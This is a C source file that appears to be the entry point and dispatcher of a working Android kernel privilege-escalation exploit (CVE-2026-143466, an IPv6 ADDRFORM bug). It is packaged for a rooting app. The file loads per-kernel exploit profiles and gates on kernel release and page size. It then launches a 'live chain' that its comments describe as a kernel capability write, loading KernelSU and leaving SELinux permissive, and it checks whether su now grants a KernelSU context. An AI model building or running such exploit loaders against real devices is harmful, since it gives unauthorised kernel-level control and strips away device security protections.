/*
 * CVE-2026-143466 entry point for the merged binary.
 *
 * The app speaks one CLI: "--conf <profile> --protocol N <mode>".  This file
 * gives the IPv6 ADDRFORM endgame that same surface, so the profile's
 * "exploit" key alone decides which loader runs.  It enforces the gates the
 * timer loader does (release, page size, exploit id) before any socket is
 * opened, and it reads the kernel constants from the profile instead of a
 * compile-time header, so one binary serves every build its profile covers.
 *
 * Modes, matching what the app and the porting harness send:
 *   target      print the identity block the app scans, write nothing
 *   selfcheck   re-read the profile and report the facts it gates on
 *   shell       the live chain: UAR, capability write, KernelSU
 *   fake        the app's KernelSU watcher: report whether su already works
 *   permissive  the chain ends permissive already, so this is "shell" too
 *   probe|ids|leak   timer diagnostics; refuse instead of running a chain
 */
#define _GNU_SOURCE
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/utsname.h>

#include "exploits.h"
#include "uar466.h"
#include "params/uar466_params.h"

#define APP_PROTOCOL 4

/* Literals the app byte-scans.  "target=lynx" is shared with the timer on
 * purpose: it means "this binary is a conf-driven endgame", not "timer". */
static const char kTargetMarker[] = "target=lynx";
static const char kProtocolMarker[] = "TIMER_PROTOCOL=" "4";
static const char kExploitList[] = TIMER_EXPLOITS_MARKER;

/* The "-4k" userspace suffix is optional on both sides, like the timer. */
static int release_matches(const char *conf, const char *running)
{
    size_t a = strlen(conf), b = strlen(running);

    if (!strcmp(conf, running))
        return 1;
    if (a > 3 && !strcmp(conf + a - 3, "-4k"))
        a -= 3;
    if (b > 3 && !strcmp(running + b - 3, "-4k"))
        b -= 3;
    return a == b && !strncmp(conf, running, a);
}

/* True when su hands out a KernelSU context right now. */
static int ksu_alive(void)
{
    FILE *f = popen("/system/bin/su -c id 2>/dev/null", "r");
    char line[512];
    int ok = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
        if (strstr(line, "u:r:ksu:s0"))
            ok = 1;
    pclose(f);
    return ok;
}

int uar466_main(int argc, char **argv)
{
    const char *conf_path = NULL;
    const char *mode = NULL;
    int protocol = 0;

    for (int i = 1; i < argc; i++)
    {
        if (!strcmp(argv[i], "--conf") && i + 1 < argc)
            conf_path = argv[++i];
        else if (!strcmp(argv[i], "--protocol") && i + 1 < argc)
            protocol = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--exploit") && i + 1 < argc)
            i++;
        else if (!strncmp(argv[i], "--", 2))
        {
            /* --force and the like are timer gates; this endgame has none. */
        }
        else
        {
            mode = argv[i];
            break;
        }
    }
    if (!conf_path)
    {
        fprintf(stderr,
                "usage: %s --conf <profile> [--protocol %d]"
                " [target|selfcheck|shell|fake|permissive]\n",
                argv[0], APP_PROTOCOL);
        return 2;
    }
    if (protocol > 0 && protocol < APP_PROTOCOL)
    {
        fprintf(stderr, "[!] OLD_APP_DETECTED app_protocol=%d required=%d\n",
                protocol, APP_PROTOCOL);
        fprintf(stderr, "[!] %s\n", kProtocolMarker);
        fprintf(stderr, "Update Chillet's Laboratory, then install the"
                " exploit again.\n");
        return 78;
    }

    char why[256] = {0};
    if (uar466_params_load(conf_path, why, sizeof(why)))
    {
        fprintf(stderr, "[-] %s\n", why);
        return 1;
    }
    {
        const char *id = uar466_kp.exploit;
        if (id[0] && strcmp(id, UAR466_EXPLOIT_ID))
        {
            fprintf(stderr,
                    "[-] conf is for %s, this binary runs %s only\n",
                    id, UAR466_EXPLOIT_ID);
            return 1;
        }
    }

    struct utsname u;
    if (uname(&u))
    {
        fprintf(stderr, "[-] uname failed: %s\n", strerror(errno));
        return 1;
    }
    long page = sysconf(_SC_PAGESIZE);
    int release_ok = release_matches(uar466_kp.kernel_release, u.release);
    int page_ok = !uar466_kp.page_size ||
                  (long)uar466_kp.page_size == page;
    int params_ok = kernel_params_complete();

    if (mode && !strcmp(mode, "selfcheck"))
    {
        printf("conf=%s\nexploit=%s\nrelease=%s\nrunning=%s\npage_size=%lu\n"
               "running_page_size=%ld\nksu_kmi=%s\ncomplete=%d\n",
               conf_path,
               uar466_kp.exploit[0] ? uar466_kp.exploit : UAR466_EXPLOIT_ID,
               uar466_kp.kernel_release, u.release, uar466_kp.page_size,
               page, uar466_kp.ksu_kmi[0] ? uar466_kp.ksu_kmi : "(none)",
               params_ok);
        return (release_ok && page_ok && params_ok) ? 0 : 1;
    }

    if (mode && !strcmp(mode, "target"))
    {
        printf("%s\ndevice=uar466\nkernel=%s\npagesize=%ld\nprofile=%s\n"
               "conf=%s\nexploit=%s\nprotocol=%d\n%s\n%s\n",
               kTargetMarker, u.release, page,
               uar466_kp.ksu_kmi[0] ? uar466_kp.ksu_kmi : "unknown",
               conf_path, UAR466_EXPLOIT_ID, APP_PROTOCOL,
               kProtocolMarker, kExploitList);
        return 0;
    }

    /*
     * Same wording as the timer loader's gates: FailureClassifier matches
     * these literals, so a refused profile is reported as the structural
     * mismatch it is instead of an unknown failure.
     */
    if (!release_ok)
    {
        fprintf(stderr, "[-] conf release mismatch: conf=%s running=%s\n",
                uar466_kp.kernel_release, u.release);
        return 1;
    }
    if (!page_ok)
    {
        fprintf(stderr, "[-] conf page size mismatch: conf=%lu running=%ld\n",
                uar466_kp.page_size, page);
        return 1;
    }
    if (!params_ok)
    {
        fprintf(stderr, "[-] conf missing required fields: %s\n", conf_path);
        return 1;
    }
    if (!uar466_kp.ksu_kmi[0])
    {
        fprintf(stderr, "[-] conf missing required fields: %s (no ksu_kmi)\n",
                conf_path);
        return 1;
    }

    /*
     * The chain is one run: the shell stage loads KernelSU itself, so the
     * app's follow-up "fake" stage only has to report the result.  Re-running
     * the chain there would spend a second kernel write this exploit cannot
     * undo.
     */
    if (mode && !strcmp(mode, "fake"))
    {
        if (ksu_alive())
        {
            printf("KSU_LOADED\nsu hands out u:r:ksu:s0\n");
            return 0;
        }
        printf("[ksu] ksud missing or not loaded; the shell stage loads it\n");
        printf("[ksu] ksud missing\n");
        return 1;
    }

    if (mode && (!strcmp(mode, "probe") || !strcmp(mode, "ids") ||
                 !strcmp(mode, "leak")))
    {
        fprintf(stderr, "[-] %s is a timer diagnostic; %s has no"
                " equivalent\n", mode, UAR466_EXPLOIT_ID);
        return 2;
    }

    /* "shell", "permissive", and a bare profile all mean the live chain.
     * Anything else is a mode this endgame does not have: refuse rather than
     * guess, so a mistyped run cannot open a socket. */
    if (mode && strcmp(mode, "shell") && strcmp(mode, "permissive"))
    {
        fprintf(stderr, "[-] unsupported mode for %s: %s\n",
                UAR466_EXPLOIT_ID, mode);
        return 2;
    }

    (void)printf("=== CVE-2026-143466 ===\nconf=%s\nrelease=%s\n"
                 "pagesize=%ld\nksu_kmi=%s\n", conf_path, u.release, page,
                 uar466_kp.ksu_kmi);
    (void)fflush(stdout);
    return uar466_engine_main(argc, argv);
}
